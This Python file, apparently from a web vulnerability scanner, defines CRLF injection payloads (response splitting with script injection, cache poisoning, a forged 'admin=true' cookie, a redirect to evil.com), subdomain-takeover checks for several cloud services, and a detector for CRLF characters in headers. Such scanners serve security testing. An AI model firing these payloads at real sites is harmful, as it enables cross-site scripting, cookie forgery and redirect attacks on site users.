import re
from typing import Dict, List, Any


class CRLFSubdomainExploits:
    """CRLF Injection and Subdomain Takeover exploits."""

    def generate_crlf_payloads(self) -> List[Dict]:
        return [
            {'name': 'Basic CRLF', 'payload': '%0d%0aInjected-Header: evil', 'severity': 'HIGH', 'type': 'crlf'},
            {'name': 'CRLF XSS', 'payload': '%0d%0aContent-Type: text/html%0d%0a%0d%0a<script>alert(1)</script>', 'severity': 'CRITICAL', 'type': 'crlf'},
            {'name': 'CRLF Cache Poison', 'payload': '%0d%0aX-Injected: <script>alert(1)</script>', 'severity': 'CRITICAL', 'type': 'crlf'},
            {'name': 'CRLF Cookie Injection', 'payload': '%0d%0aSet-Cookie: admin=true', 'severity': 'HIGH', 'type': 'crlf'},
            {'name': 'CRLF Redirect', 'payload': '%0d%0aLocation: https://evil.com', 'severity': 'HIGH', 'type': 'crlf'},
            {'name': 'Double CRLF', 'payload': '%0d%0a%0d%0a<script>alert(1)</script>', 'severity': 'CRITICAL', 'type': 'crlf'},
            {'name': 'Unicode CRLF', 'payload': '%E5%98%8A%E5%98%8DInjected-Header: evil', 'severity': 'HIGH', 'type': 'crlf'},
            {'name': 'CRLF in URL path', 'payload': '/page%0d%0aX-Injected:%20evil', 'severity': 'HIGH', 'type': 'crlf'},
        ]

    def generate_subdomain_takeover_checks(self) -> List[Dict]:
        return [
            {'name': 'Dangling CNAME', 'description': 'CNAME points to unclaimed resource', 'severity': 'HIGH', 'type': 'subdomain_takeover'},
            {'name': 'AWS S3 Bucket', 'payload': 'Check if subdomain points to non-existent S3 bucket', 'severity': 'HIGH', 'type': 'subdomain_takeover'},
            {'name': 'Azure Blob', 'payload': 'Check if subdomain points to unclaimed Azure storage', 'severity': 'HIGH', 'type': 'subdomain_takeover'},
            {'name': 'Heroku App', 'payload': 'Check if subdomain points to deleted Heroku app', 'severity': 'HIGH', 'type': 'subdomain_takeover'},
            {'name': 'GitHub Pages', 'payload': 'Check if subdomain points to unclaimed GitHub Pages', 'severity': 'HIGH', 'type': 'subdomain_takeover'},
            {'name': 'Shopify', 'payload': 'Check if subdomain points to unclaimed Shopify store', 'severity': 'MEDIUM', 'type': 'subdomain_takeover'},
            {'name': 'Fastly', 'payload': 'Check if subdomain points to unclaimed Fastly service', 'severity': 'MEDIUM', 'type': 'subdomain_takeover'},
            {'name': 'CloudFront', 'payload': 'Check if subdomain points to non-existent CloudFront distribution', 'severity': 'HIGH', 'type': 'subdomain_takeover'},
        ]

    def detect_crlf_indicators(self, headers: Dict) -> List[Dict]:
        findings = []
        for key, val in headers.items():
            if '\r' in str(val) or '\n' in str(val):
                findings.append({'type': 'crlf_injection', 'severity': 'CRITICAL', 'detail': f'Header {key} contains CRLF characters', 'confidence': 0.9})
        return findings
